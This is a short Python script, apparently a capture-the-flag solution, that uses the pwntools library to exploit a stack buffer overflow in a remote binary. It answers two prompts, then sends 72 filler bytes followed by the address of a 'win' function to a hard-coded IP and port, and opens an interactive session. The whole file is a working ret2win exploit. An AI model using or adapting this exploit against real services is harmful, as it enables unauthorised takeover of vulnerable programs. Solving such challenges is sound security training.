#!/usr/bin/env python3
from pwn import *

HOST = "136.115.87.65"
PORT = 31780

exe = "./main"
win = 0x401236

payload = b"A" * 72 + p64(win)

# Local:
# io = process(exe)

# Remote:
io = remote(HOST, PORT)

io.sendlineafter(b"whats your name?", b"khoa")
io.sendlineafter(b"hows your day?", payload)

io.interactive()